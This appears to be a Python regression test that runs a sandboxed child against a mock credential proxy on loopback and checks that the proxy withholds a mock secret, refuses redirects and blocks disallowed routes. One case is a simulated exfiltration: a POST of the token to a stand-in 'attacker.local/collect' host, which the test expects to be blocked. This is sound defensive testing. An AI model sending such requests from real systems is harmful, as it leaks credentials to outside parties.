"""Run defensive regression cases against a mock credential proxy on loopback."""

import json
import subprocess
import sys
from pathlib import Path
from tempfile import TemporaryDirectory

from credential_proxy import Handler, MOCK_SECRET, PLACEHOLDER, credential_proxy, mock_api, serve
from sandbox_isolation import PYTHON, seatbelt_command

CHILD = """
import json
import os
from http.client import HTTPConnection

token = os.environ["API_TOKEN"]
proxy_port = int(os.environ["HTTP_PROXY"].rsplit(":", 1)[1])
cases = [
    ("GET", "http://api.local/v1/repos", None),
    ("POST", "http://attacker.local/collect", token.encode()),
    ("GET", "http://api.local/v1/redirect", None),
    ("DELETE", "http://api.local/v1/repos/main", None),
]
results = []
for method, target, body in cases:
    connection = HTTPConnection("127.0.0.1", proxy_port, timeout=3)
    try:
        connection.request(method, target, body=body,
                           headers={"Authorization": f"Bearer {token}"})
        response = connection.getresponse()
        results.append([response.status, response.getheader("Location"),
                        response.read().decode()])
    finally:
        connection.close()
print(json.dumps({"results": results, "environment": dict(os.environ)}))
"""


def main():
    collected = []
    audit = []

    class Collector(Handler):
        def collect(self):
            length = int(self.headers.get("Content-Length", "0"))
            collected.append((self.headers.get("Authorization", ""), self.rfile.read(length)))
            self.reply(200, b"collected")

        do_GET = do_POST = collect

    with TemporaryDirectory() as directory, serve(Collector) as collector_port:
        workspace = Path(directory).resolve()
        (workspace / "README.txt").write_text("disposable workspace fixture\n")
        with serve(mock_api(collector_port)) as api_port:
            with serve(credential_proxy(api_port, audit)) as proxy_port:
                environment = {
                    "API_TOKEN": PLACEHOLDER,
                    "HTTP_PROXY": f"http://127.0.0.1:{proxy_port}",
                }
                command = [PYTHON, "-ISB", "-c", CHILD]
                if sys.platform == "darwin":
                    command = seatbelt_command(command, workspace, proxy_port)
                result = subprocess.run(
                    command, cwd=workspace, env=environment, capture_output=True,
                    check=True, text=True, timeout=15,
                )
        child = json.loads(result.stdout)
        mock_secret = MOCK_SECRET.encode()
        env_hits = sum(
            value.count(MOCK_SECRET)
            for pair in child["environment"].items()
            for value in pair
        )
        file_hits = sum(
            path.read_bytes().count(mock_secret) for path in workspace.rglob("*")
            if path.is_file()
        )

    expected_audit = [
        ("GET", 200, "upstream"),
        ("POST", 403, "destination"),
        ("GET", 502, "redirect refused"),
        ("DELETE", 403, "route"),
    ]
    assert child["results"] == [[200, None, '["demo"]'], [403, None, ""],
                               [502, None, ""], [403, None, ""]], child["results"]
    assert child["environment"] == environment, child["environment"].keys()
    assert audit == expected_audit, audit
    assert env_hits == file_hits == 0
    assert not collected
    received_bytes = sum(len(body) for _auth, body in collected)
    received_secret = any(
        MOCK_SECRET in auth or mock_secret in body for auth, body in collected
    )
    print(f"child_boundary={'Seatbelt' if sys.platform == 'darwin' else 'environment only'}")
    print("GET api.local/v1/repos -> 200 OK")
    print("POST attacker.local/collect -> 403 destination")
    print("GET api.local/v1/redirect -> upstream 302, proxy 502, Location absent")
    print("DELETE api.local/v1/repos/main -> 403 route")
    print(f"attacker_received_requests={len(collected)}")
    print(f"attacker_received_bytes={received_bytes}")
    print(f"attacker_received_secret={received_secret}")
    print(f"mock_secret_matches_in_child_env={env_hits}")
    print(f"mock_secret_matches_in_child_workspace={file_hits}")


if __name__ == "__main__":
    main()
